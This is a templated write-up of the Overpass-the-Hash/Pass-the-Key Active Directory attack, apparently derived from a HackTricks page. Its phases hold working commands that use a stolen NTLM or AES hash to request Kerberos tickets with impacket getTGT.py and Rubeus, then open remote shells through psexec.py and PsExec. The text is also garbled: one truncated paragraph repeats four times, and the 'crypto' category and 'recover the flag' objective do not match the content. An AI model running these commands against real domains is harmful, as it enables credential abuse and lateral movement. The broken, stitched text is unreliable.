# Over Pass the Hash/Pass the Key

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DB93518BF6C7C22`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

The Overpass The Hash/Pass The Key (PTK) attack is designed for environments where the traditional NTLM protocol is restricted, and Kerberos authentication takes precedence. This attack leverages the NTLM hash or AES keys of a user to solicit Kerberos tickets, enabling unauthorized access to resources within a network. To execute this attack, the initial step involves acquiring the NTLM hash or password of the targeted user's account. Upon securing this information, a Ticket Granting Ticket (TGT) for the account can be obtained, allowing the attacker to access services or machines to which the user has permissions. The process can be initiated with the following commands: For scenarios neces

## Concept

The Overpass The Hash/Pass The Key (PTK) attack is designed for environments where the traditional NTLM protocol is restricted, and Kerberos authentication takes precedence. This attack leverages the NTLM hash or AES keys of a user to solicit Kerberos tickets, enabling unauthorized access to resources within a network. To execute this attack, the initial step involves acquiring the NTLM hash or password of the targeted user's account. Upon securing this information, a Ticket Granting Ticket (TGT) for the account can be obtained, allowing the attacker to access services or machines to which the user has permissions. The process can be initiated with the following commands: For scenarios neces

## Objective

Reproduce the documented solution for Over Pass the Hash/Pass the Key and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Overpass The Hash/Pass The Key (PTK)
- Overpass The Hash/Pass The Key (PTK) (command 2)
- Overpass The Hash/Pass The Key (PTK) (command 3)

## Tools

python, impacket

## Phases

### analysis: Overpass The Hash/Pass The Key (PTK)

The Overpass The Hash/Pass The Key (PTK) attack is designed for environments where the traditional NTLM protocol is restricted, and Kerberos authentication takes precedence. This attack leverages the NTLM hash or AES keys of a user to solicit Kerberos tickets, enabling unauthorized access to resources within a network. To execute this attack, the initial step involves acquiring the NTLM hash or password of the targeted user's account. Upon securing this information, a Ticket Granting Ticket (TGT

```bash
python getTGT.py jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

### analysis: Overpass The Hash/Pass The Key (PTK) (command 2)

The Overpass The Hash/Pass The Key (PTK) attack is designed for environments where the traditional NTLM protocol is restricted, and Kerberos authentication takes precedence. This attack leverages the NTLM hash or AES keys of a user to solicit Kerberos tickets, enabling unauthorized access to resources within a network. To execute this attack, the initial step involves acquiring the NTLM hash or password of the targeted user's account. Upon securing this information, a Ticket Granting Ticket (TGT

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

### analysis: Overpass The Hash/Pass The Key (PTK) (command 3)

The Overpass The Hash/Pass The Key (PTK) attack is designed for environments where the traditional NTLM protocol is restricted, and Kerberos authentication takes precedence. This attack leverages the NTLM hash or AES keys of a user to solicit Kerberos tickets, enabling unauthorized access to resources within a network. To execute this attack, the initial step involves acquiring the NTLM hash or password of the targeted user's account. Upon securing this information, a Ticket Granting Ticket (TGT

```bash
.\Rubeus.exe asktgt /user: /domain: /aes256:HASH /nowrap /opsec
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
